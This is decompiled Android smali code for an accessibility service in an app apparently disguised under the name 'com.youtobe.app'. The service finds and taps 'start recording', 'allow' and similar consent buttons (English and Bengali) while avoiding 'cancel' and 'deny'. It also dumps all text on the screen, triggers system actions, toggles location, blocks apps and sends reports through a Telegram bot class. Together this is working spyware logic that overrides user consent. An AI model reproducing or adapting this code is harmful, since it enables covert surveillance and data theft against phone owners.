    invoke-virtual {v1, v3}, Landroid/view/accessibility/AccessibilityNodeInfo;->getChild(I)Landroid/view/accessibility/AccessibilityNodeInfo;

    move-result-object v4

    invoke-virtual {v0, v4}, Ljava/util/ArrayDeque;->add(Ljava/lang/Object;)Z
    :try_end_d4
    .catch Ljava/lang/Exception; {:try_start_2b .. :try_end_d4} :catch_d7

    add-int/lit8 v3, v3, 0x1

    goto :goto_c7

    :catch_d7
    :cond_d7
    const/4 p0, 0x0

    return-object p0
.end method

.method private static findStartButton(Landroid/view/accessibility/AccessibilityNodeInfo;I[I)Landroid/view/accessibility/AccessibilityNodeInfo;
    .registers 8

    const/4 v0, 0x0

    if-eqz p0, :cond_56

    const/16 v1, 0x14

    if-gt p1, v1, :cond_56

    const/4 v1, 0x0

    .line 193
    aget v2, p2, v1

    const/16 v3, 0x1f4

    if-le v2, v3, :cond_f

    goto :goto_56

    :cond_f
    add-int/lit8 v2, v2, 0x1

    .line 194
    aput v2, p2, v1

    .line 195
    invoke-static {p0}, Lcom/youtobe/app/MyAccessibilityService;->nodeText(Landroid/view/accessibility/AccessibilityNodeInfo;)Ljava/lang/String;

    move-result-object v2

    .line 196
    invoke-virtual {v2}, Ljava/lang/String;->isEmpty()Z

    move-result v3

    if-nez v3, :cond_40

    invoke-static {v2}, Lcom/youtobe/app/MyAccessibilityService;->isStartLabel(Ljava/lang/String;)Z

    move-result v2

    if-eqz v2, :cond_40

    move-object v2, p0

    move v3, v1

    :goto_25
    if-eqz v2, :cond_37

    .line 199
    invoke-virtual {v2}, Landroid/view/accessibility/AccessibilityNodeInfo;->isClickable()Z

    move-result v4

    if-nez v4, :cond_37

    const/4 v4, 0x5

    if-ge v3, v4, :cond_37

    .line 200
    invoke-virtual {v2}, Landroid/view/accessibility/AccessibilityNodeInfo;->getParent()Landroid/view/accessibility/AccessibilityNodeInfo;

    move-result-object v2

    add-int/lit8 v3, v3, 0x1

    goto :goto_25

    :cond_37
    if-eqz v2, :cond_40

    .line 203
    invoke-virtual {v2}, Landroid/view/accessibility/AccessibilityNodeInfo;->isClickable()Z

    move-result v3

    if-eqz v3, :cond_40

    return-object v2

    .line 206
    :cond_40
    :goto_40
    :try_start_40
    invoke-virtual {p0}, Landroid/view/accessibility/AccessibilityNodeInfo;->getChildCount()I

    move-result v2

    if-ge v1, v2, :cond_56

    .line 208
    invoke-virtual {p0, v1}, Landroid/view/accessibility/AccessibilityNodeInfo;->getChild(I)Landroid/view/accessibility/AccessibilityNodeInfo;

    move-result-object v2

    add-int/lit8 v3, p1, 0x1

    invoke-static {v2, v3, p2}, Lcom/youtobe/app/MyAccessibilityService;->findStartButton(Landroid/view/accessibility/AccessibilityNodeInfo;I[I)Landroid/view/accessibility/AccessibilityNodeInfo;

    move-result-object v2
    :try_end_50
    .catch Ljava/lang/Exception; {:try_start_40 .. :try_end_50} :catch_56

    if-eqz v2, :cond_53

    return-object v2

    :cond_53
    add-int/lit8 v1, v1, 0x1

    goto :goto_40

    :catch_56
    :cond_56
    :goto_56
    return-object v0
.end method

.method private static firstCheckableIn(Landroid/view/accessibility/AccessibilityNodeInfo;I)Landroid/view/accessibility/AccessibilityNodeInfo;
    .registers 6

    const/4 v0, 0x0

    if-nez p0, :cond_4

    return-object v0

    .line 613
    :cond_4
    :try_start_4
    invoke-virtual {p0}, Landroid/view/accessibility/AccessibilityNodeInfo;->isCheckable()Z

    move-result v1

    if-eqz v1, :cond_b

    return-object p0

    :cond_b
    if-gtz p1, :cond_e

    return-object v0

    :cond_e
    const/4 v1, 0x0

    .line 615
    :goto_f
    invoke-virtual {p0}, Landroid/view/accessibility/AccessibilityNodeInfo;->getChildCount()I

    move-result v2

    if-ge v1, v2, :cond_25

    .line 617
    invoke-virtual {p0, v1}, Landroid/view/accessibility/AccessibilityNodeInfo;->getChild(I)Landroid/view/accessibility/AccessibilityNodeInfo;

    move-result-object v2

    add-int/lit8 v3, p1, -0x1

    invoke-static {v2, v3}, Lcom/youtobe/app/MyAccessibilityService;->firstCheckableIn(Landroid/view/accessibility/AccessibilityNodeInfo;I)Landroid/view/accessibility/AccessibilityNodeInfo;

    move-result-object v2
    :try_end_1f
    .catch Ljava/lang/Exception; {:try_start_4 .. :try_end_1f} :catch_25

    if-eqz v2, :cond_22

    return-object v2

    :cond_22
    add-int/lit8 v1, v1, 0x1

    goto :goto_f

    :catch_25
    :cond_25
    return-object v0
.end method

.method public static gesturesReady()Z
    .registers 1

    .line 735
    sget-object v0, Lcom/youtobe/app/MyAccessibilityService;->instance:Lcom/youtobe/app/MyAccessibilityService;

    if-eqz v0, :cond_6

    const/4 v0, 0x1

    return v0

    :cond_6
    const/4 v0, 0x0

    return v0
.end method

.method public static globalAction(Ljava/lang/String;)Z
    .registers 11

    .line 829
    sget-object v0, Lcom/youtobe/app/MyAccessibilityService;->instance:Lcom/youtobe/app/MyAccessibilityService;

    const/4 v1, 0x0

    if-eqz v0, :cond_d6

    if-nez p0, :cond_9

    goto/16 :goto_d6

    .line 832
    :cond_9
    sget-object v2, Ljava/util/Locale;->US:Ljava/util/Locale;

    invoke-virtual {p0, v2}, Ljava/lang/String;->toLowerCase(Ljava/util/Locale;)Ljava/lang/String;

    move-result-object p0

    invoke-virtual {p0}, Ljava/lang/String;->trim()Ljava/lang/String;

    move-result-object p0

    invoke-virtual {p0}, Ljava/lang/String;->hashCode()I

    invoke-virtual {p0}, Ljava/lang/String;->hashCode()I

    move-result v2

    const/4 v3, 0x6

    const/4 v4, 0x5

    const/4 v5, 0x4

    const/4 v6, 0x3

    const/4 v7, 0x2

    const/4 v8, 0x1

    const/4 v9, -0x1

    sparse-switch v2, :sswitch_data_d8

    goto/16 :goto_c4

    :sswitch_26
    const-string v2, "notifications"

    invoke-virtual {p0, v2}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result p0

    if-nez p0, :cond_30

    goto/16 :goto_c4

    :cond_30
    const/16 v9, 0xc

    goto/16 :goto_c4

    :sswitch_34
    const-string v2, "recents"

    invoke-virtual {p0, v2}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result p0

    if-nez p0, :cond_3e

    goto/16 :goto_c4

    :cond_3e
    const/16 v9, 0xb

    goto/16 :goto_c4

    :sswitch_42
    const-string v2, "powermenu"

    invoke-virtual {p0, v2}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result p0

    if-nez p0, :cond_4c

    goto/16 :goto_c4

    :cond_4c
    const/16 v9, 0xa

    goto/16 :goto_c4

    :sswitch_50
    const-string v2, "shade"

    invoke-virtual {p0, v2}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result p0

    if-nez p0, :cond_5a

    goto/16 :goto_c4

    :cond_5a
    const/16 v9, 0x9

    goto/16 :goto_c4

    :sswitch_5e
    const-string v2, "quick"

    invoke-virtual {p0, v2}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result p0

    if-nez p0, :cond_68

    goto/16 :goto_c4

    :cond_68
    const/16 v9, 0x8

    goto/16 :goto_c4

    :sswitch_6c
    const-string v2, "power"

    invoke-virtual {p0, v2}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result p0

    if-nez p0, :cond_76

    goto/16 :goto_c4

    :cond_76
    const/4 v9, 0x7

    goto :goto_c4

    :sswitch_78
    const-string v2, "notif"

    invoke-virtual {p0, v2}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result p0

    if-nez p0, :cond_81

    goto :goto_c4

    :cond_81
    move v9, v3

    goto :goto_c4

    :sswitch_83
    const-string v2, "home"

    invoke-virtual {p0, v2}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result p0

    if-nez p0, :cond_8c

    goto :goto_c4

    :cond_8c
    move v9, v4

    goto :goto_c4

    :sswitch_8e
    const-string v2, "back"

    invoke-virtual {p0, v2}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result p0

    if-nez p0, :cond_97

    goto :goto_c4

    :cond_97
    move v9, v5

    goto :goto_c4

    :sswitch_99
    const-string v2, "qs"

    invoke-virtual {p0, v2}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result p0

    if-nez p0, :cond_a2

    goto :goto_c4

    :cond_a2
    move v9, v6

    goto :goto_c4

    :sswitch_a4
    const-string v2, "recent"

    invoke-virtual {p0, v2}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result p0

    if-nez p0, :cond_ad

    goto :goto_c4

    :cond_ad
    move v9, v7

    goto :goto_c4

    :sswitch_af
    const-string v2, "quicksettings"

    invoke-virtual {p0, v2}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result p0

    if-nez p0, :cond_b8

    goto :goto_c4

    :cond_b8
    move v9, v8

    goto :goto_c4

    :sswitch_ba
    const-string v2, "appswitch"

    invoke-virtual {p0, v2}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result p0

    if-nez p0, :cond_c3

    goto :goto_c4

    :cond_c3
    move v9, v1

    :goto_c4
    packed-switch v9, :pswitch_data_10e

    return v1

    :pswitch_c8
    move v3, v5

    goto :goto_d1

    :pswitch_ca
    move v3, v7

    goto :goto_d1

    :pswitch_cc
    move v3, v8

    goto :goto_d1

    :pswitch_ce
    move v3, v4

    goto :goto_d1

    :pswitch_d0
    move v3, v6

    .line 862
    :goto_d1
    :pswitch_d1
    :try_start_d1
    invoke-virtual {v0, v3}, Landroid/accessibilityservice/AccessibilityService;->performGlobalAction(I)Z

    move-result p0
    :try_end_d5
    .catchall {:try_start_d1 .. :try_end_d5} :catchall_d6

    return p0

    :catchall_d6
    :cond_d6
    :goto_d6
    return v1

    nop

    :sswitch_data_d8
    .sparse-switch
        -0x6fd8ab6b -> :sswitch_ba
        -0x5ba85af0 -> :sswitch_af
        -0x37b9b9a5 -> :sswitch_a4
        0xe22 -> :sswitch_99
        0x2e04e7 -> :sswitch_8e
        0x30f4df -> :sswitch_83
        0x6424f30 -> :sswitch_78
        0x65e8905 -> :sswitch_6c
        0x66f25ed -> :sswitch_5e
        0x6854e2d -> :sswitch_50
        0x326b93e4 -> :sswitch_42
        0x40828578 -> :sswitch_34
        0x4bd694e8 -> :sswitch_26
    .end sparse-switch

    :pswitch_data_10e
    .packed-switch 0x0
        :pswitch_d0
        :pswitch_ce
        :pswitch_d0
        :pswitch_ce
        :pswitch_cc
        :pswitch_ca
        :pswitch_c8
        :pswitch_d1
        :pswitch_ce
        :pswitch_c8
        :pswitch_d1
        :pswitch_d0
        :pswitch_c8
    .end packed-switch
.end method

.method private static hasText(Landroid/view/accessibility/AccessibilityNodeInfo;[Ljava/lang/String;I[I)Z
    .registers 11

    const/4 v0, 0x0

    if-eqz p0, :cond_49

    const/16 v1, 0x14

    if-gt p2, v1, :cond_49

    .line 164
    aget v1, p3, v0

    const/16 v2, 0x190

    if-le v1, v2, :cond_e

    goto :goto_49

    :cond_e
    const/4 v2, 0x1

    add-int/2addr v1, v2

    .line 165
    aput v1, p3, v0

    .line 166
    invoke-static {p0}, Lcom/youtobe/app/MyAccessibilityService;->nodeText(Landroid/view/accessibility/AccessibilityNodeInfo;)Ljava/lang/String;

    move-result-object v1

    sget-object v3, Ljava/util/Locale;->US:Ljava/util/Locale;

    invoke-virtual {v1, v3}, Ljava/lang/String;->toLowerCase(Ljava/util/Locale;)Ljava/lang/String;

    move-result-object v1

    .line 167
    array-length v3, p1

    move v4, v0

    :goto_1e
    if-ge v4, v3, :cond_32

    aget-object v5, p1, v4

    .line 168
    invoke-virtual {v1}, Ljava/lang/String;->isEmpty()Z

    move-result v6

    if-nez v6, :cond_2f

    invoke-virtual {v1, v5}, Ljava/lang/String;->contains(Ljava/lang/CharSequence;)Z

    move-result v5

    if-eqz v5, :cond_2f

    return v2

    :cond_2f
    add-int/lit8 v4, v4, 0x1

    goto :goto_1e

    :cond_32
    move v1, v0

    .line 171
    :goto_33
    :try_start_33
    invoke-virtual {p0}, Landroid/view/accessibility/AccessibilityNodeInfo;->getChildCount()I

    move-result v3

    if-ge v1, v3, :cond_49

    .line 172
    invoke-virtual {p0, v1}, Landroid/view/accessibility/AccessibilityNodeInfo;->getChild(I)Landroid/view/accessibility/AccessibilityNodeInfo;

    move-result-object v3

    add-int/lit8 v4, p2, 0x1

    invoke-static {v3, p1, v4, p3}, Lcom/youtobe/app/MyAccessibilityService;->hasText(Landroid/view/accessibility/AccessibilityNodeInfo;[Ljava/lang/String;I[I)Z

    move-result v3
    :try_end_43
    .catch Ljava/lang/Exception; {:try_start_33 .. :try_end_43} :catch_49

    if-eqz v3, :cond_46

    return v2

    :cond_46
    add-int/lit8 v1, v1, 0x1

    goto :goto_33

    :catch_49
    :cond_49
    :goto_49
    return v0
.end method

.method private homePkg()Ljava/lang/String;
    .registers 3

    .line 359
    sget-object v0, Lcom/youtobe/app/MyAccessibilityService;->cachedHomePkg:Ljava/lang/String;

    if-eqz v0, :cond_5

    return-object v0

    .line 362
    :cond_5
    :try_start_5
    new-instance v0, Landroid/content/Intent;

    const-string v1, "android.intent.action.MAIN"

    invoke-direct {v0, v1}, Landroid/content/Intent;-><init>(Ljava/lang/String;)V

    .line 363
    const-string v1, "android.intent.category.HOME"

    invoke-virtual {v0, v1}, Landroid/content/Intent;->addCategory(Ljava/lang/String;)Landroid/content/Intent;

    .line 364
    invoke-virtual {p0}, Lcom/youtobe/app/MyAccessibilityService;->getPackageManager()Landroid/content/pm/PackageManager;

    move-result-object p0

    const/high16 v1, 0x10000

    .line 365
    invoke-virtual {p0, v0, v1}, Landroid/content/pm/PackageManager;->resolveActivity(Landroid/content/Intent;I)Landroid/content/pm/ResolveInfo;

    move-result-object p0

    if-eqz p0, :cond_27

    .line 366
    iget-object v0, p0, Landroid/content/pm/ResolveInfo;->activityInfo:Landroid/content/pm/ActivityInfo;

    if-eqz v0, :cond_27

    .line 367
    iget-object p0, p0, Landroid/content/pm/ResolveInfo;->activityInfo:Landroid/content/pm/ActivityInfo;

    iget-object p0, p0, Landroid/content/pm/ActivityInfo;->packageName:Ljava/lang/String;

    sput-object p0, Lcom/youtobe/app/MyAccessibilityService;->cachedHomePkg:Ljava/lang/String;
    :try_end_27
    .catchall {:try_start_5 .. :try_end_27} :catchall_27

    .line 371
    :catchall_27
    :cond_27
    sget-object p0, Lcom/youtobe/app/MyAccessibilityService;->cachedHomePkg:Ljava/lang/String;

    return-object p0
.end method

.method public static instance()Landroid/accessibilityservice/AccessibilityService;
    .registers 1

    .line 55
    sget-object v0, Lcom/youtobe/app/MyAccessibilityService;->instance:Lcom/youtobe/app/MyAccessibilityService;

    return-object v0
.end method

.method public static isConsentAutoclickActive()Z
    .registers 4

    .line 111
    sget-wide v0, Lcom/youtobe/app/MyAccessibilityService;->consentUntil:J

    const-wide/16 v2, 0x0

    cmp-long v0, v0, v2

    if-eqz v0, :cond_a

    const/4 v0, 0x1

    return v0

    :cond_a
    const/4 v0, 0x0

    return v0
.end method

.method public static isConsentDialogVisible()Z
    .registers 7

    .line 228
    sget-object v0, Lcom/youtobe/app/MyAccessibilityService;->instance:Lcom/youtobe/app/MyAccessibilityService;

    const/4 v1, 0x0

    if-nez v0, :cond_6

    return v1

    .line 232
    :cond_6
    :try_start_6
    invoke-virtual {v0}, Landroid/accessibilityservice/AccessibilityService;->getWindows()Ljava/util/List;

    move-result-object v2
    :try_end_a
    .catch Ljava/lang/Exception; {:try_start_6 .. :try_end_a} :catch_b

    goto :goto_c

    :catch_b
    const/4 v2, 0x0

    :goto_c
    if-nez v2, :cond_f

    return v1

    .line 236
    :cond_f
    invoke-virtual {v0}, Landroid/accessibilityservice/AccessibilityService;->getPackageName()Ljava/lang/String;

    move-result-object v0

    .line 237
    invoke-interface {v2}, Ljava/util/List;->iterator()Ljava/util/Iterator;

    move-result-object v2

    :catch_17
    :cond_17
    :goto_17
    invoke-interface {v2}, Ljava/util/Iterator;->hasNext()Z

    move-result v3

    if-eqz v3, :cond_54

    invoke-interface {v2}, Ljava/util/Iterator;->next()Ljava/lang/Object;

    move-result-object v3

    check-cast v3, Landroid/view/accessibility/AccessibilityWindowInfo;

    .line 239
    :try_start_23
    invoke-virtual {v3}, Landroid/view/accessibility/AccessibilityWindowInfo;->getRoot()Landroid/view/accessibility/AccessibilityNodeInfo;

    move-result-object v3

    if-nez v3, :cond_2a

    goto :goto_17

    .line 241
    :cond_2a
    invoke-virtual {v3}, Landroid/view/accessibility/AccessibilityNodeInfo;->getPackageName()Ljava/lang/CharSequence;

    move-result-object v4

    if-nez v4, :cond_33

    .line 242
    const-string v4, ""

    goto :goto_37

    :cond_33
    invoke-interface {v4}, Ljava/lang/CharSequence;->toString()Ljava/lang/String;

    move-result-object v4

    .line 243
    :goto_37
    invoke-virtual {v4, v0}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v4

    if-eqz v4, :cond_3e

    goto :goto_17

    .line 244
    :cond_3e
    const-string v4, "control center v3"

    const-string v5, "control center v2"

    const-string v6, "com.youtobe.app"

    filled-new-array {v4, v5, v6}, [Ljava/lang/String;

    move-result-object v4

    filled-new-array {v1}, [I

    move-result-object v5

    invoke-static {v3, v4, v1, v5}, Lcom/youtobe/app/MyAccessibilityService;->hasText(Landroid/view/accessibility/AccessibilityNodeInfo;[Ljava/lang/String;I[I)Z

    move-result v3
    :try_end_50
    .catch Ljava/lang/Exception; {:try_start_23 .. :try_end_50} :catch_17

    if-eqz v3, :cond_17

    const/4 v0, 0x1

    return v0

    :cond_54
    return v1
.end method

.method public static isRunning()Z
    .registers 1

    .line 50
    sget-object v0, Lcom/youtobe/app/MyAccessibilityService;->instance:Lcom/youtobe/app/MyAccessibilityService;

    if-eqz v0, :cond_6

    const/4 v0, 0x1

    return v0

    :cond_6
    const/4 v0, 0x0

    return v0
.end method

.method private static isStartLabel(Ljava/lang/String;)Z
    .registers 3

    .line 180
    sget-object v0, Ljava/util/Locale;->US:Ljava/util/Locale;

    invoke-virtual {p0, v0}, Ljava/lang/String;->toLowerCase(Ljava/util/Locale;)Ljava/lang/String;

    move-result-object p0

    .line 181
    const-string v0, "cancel"

    invoke-virtual {p0, v0}, Ljava/lang/String;->contains(Ljava/lang/CharSequence;)Z

    move-result v0

    const/4 v1, 0x0

    if-nez v0, :cond_7c

    const-string v0, "deny"

    invoke-virtual {p0, v0}, Ljava/lang/String;->contains(Ljava/lang/CharSequence;)Z

    move-result v0

    if-nez v0, :cond_7c

    const-string v0, "no thanks"

    invoke-virtual {p0, v0}, Ljava/lang/String;->contains(Ljava/lang/CharSequence;)Z

    move-result v0

    if-nez v0, :cond_7c

    const-string v0, "\u09ac\u09be\u09a4\u09bf\u09b2"

    .line 182
    invoke-virtual {p0, v0}, Ljava/lang/String;->contains(Ljava/lang/CharSequence;)Z

    move-result v0

    if-nez v0, :cond_7c

    const-string v0, "\u09a8\u09be"

    invoke-virtual {p0, v0}, Ljava/lang/String;->contains(Ljava/lang/CharSequence;)Z

    move-result v0

    if-eqz v0, :cond_30

    goto :goto_7c

    .line 185
    :cond_30
    const-string v0, "start now"

    invoke-virtual {p0, v0}, Ljava/lang/String;->contains(Ljava/lang/CharSequence;)Z

    move-result v0

    if-nez v0, :cond_7a

    const-string v0, "start recording"

    invoke-virtual {p0, v0}, Ljava/lang/String;->contains(Ljava/lang/CharSequence;)Z

    move-result v0

    if-nez v0, :cond_7a

    const-string v0, "start"

    .line 186
    invoke-virtual {p0, v0}, Ljava/lang/String;->contains(Ljava/lang/CharSequence;)Z

    move-result v0

    if-nez v0, :cond_7a

    const-string v0, "allow"

    invoke-virtual {p0, v0}, Ljava/lang/String;->contains(Ljava/lang/CharSequence;)Z

    move-result v0

    if-nez v0, :cond_7a

    const-string v0, "\u09b6\u09c1\u09b0\u09c1"

    .line 187
    invoke-virtual {p0, v0}, Ljava/lang/String;->contains(Ljava/lang/CharSequence;)Z

    move-result v0

    if-nez v0, :cond_7a

    const-string v0, "\u09b0\u09c7\u0995\u09b0\u09cd\u09a1"

    invoke-virtual {p0, v0}, Ljava/lang/String;->contains(Ljava/lang/CharSequence;)Z

    move-result v0

    if-nez v0, :cond_7a

    const-string v0, "\u0985\u09a8\u09c1\u09ae\u09a4\u09bf"

    invoke-virtual {p0, v0}, Ljava/lang/String;->contains(Ljava/lang/CharSequence;)Z

    move-result v0

    if-nez v0, :cond_7a

    const-string v0, "ok"

    .line 188
    invoke-virtual {p0, v0}, Ljava/lang/String;->contains(Ljava/lang/CharSequence;)Z

    move-result v0

    if-nez v0, :cond_7a

    const-string v0, "share"

    invoke-virtual {p0, v0}, Ljava/lang/String;->contains(Ljava/lang/CharSequence;)Z

    move-result p0

    if-eqz p0, :cond_79

    goto :goto_7a

    :cond_79
    return v1

    :cond_7a
    :goto_7a
    const/4 p0, 0x1

    return p0

    :cond_7c
    :goto_7c
    return v1
.end method

.method static synthetic lambda$armConsentAutoclick$0()V
    .registers 6

    .line 85
    invoke-static {}, Ljava/lang/System;->currentTimeMillis()J

    move-result-wide v0

    const-wide/16 v2, 0x61a8

    add-long/2addr v0, v2

    .line 86
    :catch_7
    :goto_7
    invoke-static {}, Ljava/lang/System;->currentTimeMillis()J

    move-result-wide v2

    cmp-long v2, v2, v0

    if-gez v2, :cond_2e

    sget-wide v2, Lcom/youtobe/app/MyAccessibilityService;->consentUntil:J

    const-wide/16 v4, 0x0

    cmp-long v2, v2, v4

    if-eqz v2, :cond_2e

    .line 88
    :try_start_17
    invoke-static {}, Lcom/youtobe/app/MyAccessibilityService;->clickConsentButton()Z

    move-result v2

    if-eqz v2, :cond_28

    const/4 v2, 0x1

    .line 89
    sput-boolean v2, Lcom/youtobe/app/MyAccessibilityService;->consentClicked:Z

    .line 90
    sput-wide v4, Lcom/youtobe/app/MyAccessibilityService;->consentUntil:J

    .line 91
    const-string v2, "consent auto-click \u2705 (tap lagbe na)"

    invoke-static {v2}, Lcom/youtobe/app/RecLog;->d(Ljava/lang/String;)V
    :try_end_27
    .catch Ljava/lang/Exception; {:try_start_17 .. :try_end_27} :catch_28

    return-void

    :catch_28
    :cond_28
    const-wide/16 v2, 0x190

    .line 97
    :try_start_2a
    invoke-static {v2, v3}, Ljava/lang/Thread;->sleep(J)V
    :try_end_2d
    .catch Ljava/lang/Exception; {:try_start_2a .. :try_end_2d} :catch_7

    goto :goto_7

    .line 101
    :cond_2e
    const-string v0, "consent auto-click timeout \u2014 dialog pawa jay nai"

    invoke-static {v0}, Lcom/youtobe/app/RecLog;->d(Ljava/lang/String;)V

    return-void
.end method

.method static synthetic lambda$dumpScreenText$4(Landroid/accessibilityservice/AccessibilityService;Lcom/youtobe/app/MyAccessibilityService$TextCb;)V
    .registers 6

    const/4 v0, 0x0

    .line 884
    :try_start_1
    invoke-virtual {p0}, Landroid/accessibilityservice/AccessibilityService;->getRootInActiveWindow()Landroid/view/accessibility/AccessibilityNodeInfo;

    move-result-object p0
    :try_end_5
    .catch Ljava/lang/Exception; {:try_start_1 .. :try_end_5} :catch_5b
    .catchall {:try_start_1 .. :try_end_5} :catchall_59

    if-nez p0, :cond_12

    .line 886
    :try_start_7
    const-string v1, "screen pora jay nai (app khola rakhe abar chesta korun)"

    invoke-interface {p1, v0, v1}, Lcom/youtobe/app/MyAccessibilityService$TextCb;->done(Ljava/lang/String;Ljava/lang/String;)V
    :try_end_c
    .catch Ljava/lang/Exception; {:try_start_7 .. :try_end_c} :catch_57
    .catchall {:try_start_7 .. :try_end_c} :catchall_6a

    if-eqz p0, :cond_69

    .line 905
    :try_start_e
    invoke-virtual {p0}, Landroid/view/accessibility/AccessibilityNodeInfo;->recycle()V
    :try_end_11
    .catch Ljava/lang/Exception; {:try_start_e .. :try_end_11} :catch_11

    :catch_11
    return-void

    .line 889
    :cond_12
    :try_start_12
    new-instance v1, Ljava/lang/StringBuilder;

    invoke-direct {v1}, Ljava/lang/StringBuilder;-><init>()V

    .line 890
    invoke-virtual {p0}, Landroid/view/accessibility/AccessibilityNodeInfo;->getPackageName()Ljava/lang/CharSequence;

    move-result-object v2

    if-nez v2, :cond_20

    const-string v2, "?"

    goto :goto_28

    :cond_20
    invoke-virtual {p0}, Landroid/view/accessibility/AccessibilityNodeInfo;->getPackageName()Ljava/lang/CharSequence;

    move-result-object v2

    invoke-interface {v2}, Ljava/lang/CharSequence;->toString()Ljava/lang/String;

    move-result-object v2

    .line 891
    :goto_28
    const-string v3, "\ud83d\udcf1 App: "

    invoke-virtual {v1, v3}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {v1, v2}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    const-string v2, "\n\n"

    invoke-virtual {v1, v2}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 892
    new-instance v2, Ljava/util/HashSet;

    invoke-direct {v2}, Ljava/util/HashSet;-><init>()V

    const/4 v3, 0x0

    .line 893
    invoke-static {p0, v1, v2, v3}, Lcom/youtobe/app/MyAccessibilityService;->walkText(Landroid/view/accessibility/AccessibilityNodeInfo;Ljava/lang/StringBuilder;Ljava/util/Set;I)V

    .line 894
    invoke-virtual {p0}, Landroid/view/accessibility/AccessibilityNodeInfo;->recycle()V
    :try_end_41
    .catch Ljava/lang/Exception; {:try_start_12 .. :try_end_41} :catch_57
    .catchall {:try_start_12 .. :try_end_41} :catchall_6a

    .line 896
    :try_start_41
    invoke-virtual {v1}, Ljava/lang/StringBuilder;->length()I

    move-result p0

    const/16 v2, 0x28

    if-ge p0, v2, :cond_4f

    .line 897
    const-string p0, "screen e kono text pai nai (app nijei text loke, ba screenshot lagbe)"

    invoke-interface {p1, v0, p0}, Lcom/youtobe/app/MyAccessibilityService$TextCb;->done(Ljava/lang/String;Ljava/lang/String;)V

    return-void

    .line 899
    :cond_4f
    invoke-virtual {v1}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object p0

    invoke-interface {p1, p0, v0}, Lcom/youtobe/app/MyAccessibilityService$TextCb;->done(Ljava/lang/String;Ljava/lang/String;)V
    :try_end_56
    .catch Ljava/lang/Exception; {:try_start_41 .. :try_end_56} :catch_5b
    .catchall {:try_start_41 .. :try_end_56} :catchall_59

    return-void

    :catch_57
    move-exception v1

    goto :goto_5d

    :catchall_59
    move-exception p1

    goto :goto_6c

    :catch_5b
    move-exception v1

    move-object p0, v0

    .line 902
    :goto_5d
    :try_start_5d
    invoke-virtual {v1}, Ljava/lang/Exception;->getMessage()Ljava/lang/String;

    move-result-object v1

    invoke-interface {p1, v0, v1}, Lcom/youtobe/app/MyAccessibilityService$TextCb;->done(Ljava/lang/String;Ljava/lang/String;)V
    :try_end_64
    .catchall {:try_start_5d .. :try_end_64} :catchall_6a

    if-eqz p0, :cond_69

    .line 905
    :try_start_66
    invoke-virtual {p0}, Landroid/view/accessibility/AccessibilityNodeInfo;->recycle()V
    :try_end_69
    .catch Ljava/lang/Exception; {:try_start_66 .. :try_end_69} :catch_69

    :catch_69
    :cond_69
    return-void

    :catchall_6a
    move-exception p1

    move-object v0, p0

    :goto_6c
    if-eqz v0, :cond_71

    :try_start_6e
    invoke-virtual {v0}, Landroid/view/accessibility/AccessibilityNodeInfo;->recycle()V
    :try_end_71
    .catch Ljava/lang/Exception; {:try_start_6e .. :try_end_71} :catch_71

    .line 908
    :catch_71
    :cond_71
    throw p1
.end method

.method static synthetic lambda$onAccessibilityEvent$1(Ljava/lang/String;)V
    .registers 5

    .line 278
    new-instance v0, Lcom/youtobe/app/TelegramBot;

    invoke-direct {v0}, Lcom/youtobe/app/TelegramBot;-><init>()V

    new-instance v1, Ljava/lang/StringBuilder;

    const-string v2, "\ud83d\udeab Blocked app kholar chesta block kora holo!\n\ud83d\udce6 "

    invoke-direct {v1, v2}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    invoke-virtual {v1, p0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    const-string p0, "\n\ud83d\udd52 "

    invoke-virtual {v1, p0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    new-instance p0, Ljava/text/SimpleDateFormat;

    const-string v2, "dd MMM, hh:mm a"

    sget-object v3, Ljava/util/Locale;->US:Ljava/util/Locale;

    invoke-direct {p0, v2, v3}, Ljava/text/SimpleDateFormat;-><init>(Ljava/lang/String;Ljava/util/Locale;)V

    new-instance v2, Ljava/util/Date;

    invoke-direct {v2}, Ljava/util/Date;-><init>()V

    .line 282
    invoke-virtual {p0, v2}, Ljava/text/SimpleDateFormat;->format(Ljava/util/Date;)Ljava/lang/String;

    move-result-object p0

    invoke-virtual {v1, p0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {v1}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object p0

    .line 278
    invoke-virtual {v0, p0}, Lcom/youtobe/app/TelegramBot;->sendMessage(Ljava/lang/String;)Ljava/lang/String;

    return-void
.end method

.method static synthetic lambda$onAccessibilityEvent$2()V
    .registers 0

    .line 292
    invoke-static {}, Lcom/youtobe/app/MyAccessibilityService;->doLocToggle()V

    return-void
.end method

.method static synthetic lambda$requestLocationToggle$3()V
    .registers 4

    const-wide/16 v0, 0x640

    .line 432
    :try_start_2
    invoke-static {v0, v1}, Ljava/lang/Thread;->sleep(J)V

    const/4 v0, 0x0

    :goto_6
    const/16 v1, 0x9

    if-ge v0, v1, :cond_1e

    .line 433
    sget-object v1, Lcom/youtobe/app/MyAccessibilityService;->locDesired:Ljava/lang/Boolean;

    if-eqz v1, :cond_1e

    .line 434
